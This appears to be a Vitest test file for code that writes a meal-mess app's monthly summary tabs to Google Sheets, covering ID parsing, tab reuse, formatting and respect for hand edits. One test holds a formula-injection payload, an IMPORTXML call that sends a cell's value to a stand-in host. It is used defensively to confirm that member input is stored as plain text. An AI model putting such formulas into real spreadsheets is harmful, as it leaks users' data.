import { describe, expect, it } from "vitest";
import {
  extractSpreadsheetId,
  rowsHash,
  tabIdFor,
  writeMonthTab,
  type SheetsApi,
} from "@/lib/sheets/tab";

function fakeApi(
  tabs: { title: string; sheetId: number }[] = [],
  current: unknown[][] = [],
) {
  const calls: object[][] = [];
  const api: SheetsApi = {
    tabs: async () => tabs,
    batchUpdate: async (_id, requests) => {
      calls.push(requests);
    },
    values: async () => current,
  };
  return { api, calls };
}

const sheet = {
  rows: [
    ["note"],
    ["Nirala Mess, November 2026", "Open"],
    [],
    ["Summary"],
    ["Meal rate", 48.2],
  ],
  headings: [1, 3],
  tableHeaders: [],
};

describe("extractSpreadsheetId", () => {
  const id = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789_-xyz";
  it("reads the id from a sheet link or a bare id", () => {
    expect(
      extractSpreadsheetId(
        `https://docs.google.com/spreadsheets/d/${id}/edit#gid=0`,
      ),
    ).toBe(id);
    expect(extractSpreadsheetId(` ${id} `)).toBe(id);
  });
  it("rejects anything else", () => {
    expect(extractSpreadsheetId("https://example.com/nope")).toBeNull();
    expect(extractSpreadsheetId("short")).toBeNull();
  });
});

describe("writeMonthTab", () => {
  it("creates a missing tab and fills it in one request", async () => {
    const { api, calls } = fakeApi();
    await writeMonthTab(
      api,
      "s",
      { title: "Nov 2026", year: 2026, month: 11 },
      sheet,
    );
    expect(calls).toHaveLength(1);
    const [add, update] = calls[0] as {
      addSheet?: { properties: { sheetId: number } };
      updateCells?: {
        range: { sheetId: number };
        rows: {
          values: {
            userEnteredValue: object;
            userEnteredFormat: { textFormat: { bold: boolean } };
          }[];
        }[];
      };
    }[];
    expect(add.addSheet?.properties.sheetId).toBe(tabIdFor(2026, 11));
    expect(update.updateCells?.range).toEqual({ sheetId: 202611 }); // whole tab, so old cells are cleared
    expect(update.updateCells?.rows[4].values[1].userEnteredValue).toEqual({
      numberValue: 48.2,
    });
    expect(
      update.updateCells?.rows[1].values[0].userEnteredFormat.textFormat.bold,
    ).toBe(true);
    expect(
      update.updateCells?.rows[4].values[0].userEnteredFormat.textFormat.bold,
    ).toBe(false);
  });

  it("writes text typed by members as plain text, never as a formula", async () => {
    // stringValue is stored literally (Sheets API ExtendedValue); formulaValue would run it.
    const { api, calls } = fakeApi();
    await writeMonthTab(
      api,
      "s",
      { title: "Nov 2026", year: 2026, month: 11 },
      {
        rows: [['=IMPORTXML("http://x/?"&A1,"//a")', "+1", "@x"]],
        headings: [],
        tableHeaders: [],
      },
    );
    const json = JSON.stringify(calls);
    expect(json).not.toContain("formulaValue");
    expect(json).toContain('"stringValue":"=IMPORTXML');
  });

  it("reuses an existing tab without adding one", async () => {
    const { api, calls } = fakeApi([{ title: "Nov 2026", sheetId: 7 }]);
    await writeMonthTab(
      api,
      "s",
      { title: "Nov 2026", year: 2026, month: 11 },
      sheet,
    );
    const requests = calls[0] as {
      addSheet?: object;
      updateCells?: { range: { sheetId: number } };
    }[];
    expect(requests.some((r) => r.addSheet)).toBe(false);
    expect(requests[0].updateCells?.range.sheetId).toBe(7);
  });
});

describe("hand edits in the app's tab", () => {
  const tab = { title: "Nov 2026", year: 2026, month: 11 };

  it("writes nothing when the tab already shows what the app would write (the every-minute check)", async () => {
    // Google hands back trailing blanks and numbers as numbers; the fingerprint ignores the difference.
    const { api, calls } = fakeApi(
      [{ title: "Nov 2026", sheetId: 7 }],
      [
        ["note", ""],
        ["Nirala Mess, November 2026", "Open"],
        [],
        ["Summary"],
        ["Meal rate", 48.2],
        [],
      ],
    );
    const result = await writeMonthTab(
      api,
      "s",
      tab,
      sheet,
      rowsHash(sheet.rows),
    );
    expect(calls).toHaveLength(0);
    expect(result).toEqual({ hash: rowsHash(sheet.rows), wrote: false });
  });

  it("writes when the tab is untouched but the app's numbers changed", async () => {
    const { api, calls } = fakeApi(
      [{ title: "Nov 2026", sheetId: 7 }],
      sheet.rows,
    );
    const changed = {
      ...sheet,
      rows: sheet.rows.map((r) =>
        r[0] === "Meal rate" ? ["Meal rate", 50] : r,
      ),
    };
    const result = await writeMonthTab(
      api,
      "s",
      tab,
      changed,
      rowsHash(sheet.rows),
    );
    expect(calls).toHaveLength(1);
    expect(result).toEqual({ hash: rowsHash(changed.rows), wrote: true });
  });

  it("leaves an edited tab alone and returns what's in it", async () => {
    const edited = [
      ["note"],
      ["Nirala Mess, November 2026", "Open"],
      [],
      ["Summary"],
      ["Meal rate", 50],
    ];
    const { api, calls } = fakeApi([{ title: "Nov 2026", sheetId: 7 }], edited);
    const result = await writeMonthTab(
      api,
      "s",
      tab,
      sheet,
      rowsHash(sheet.rows),
    );
    expect(calls).toHaveLength(0);
    expect(result).toEqual({ edited });
  });
});
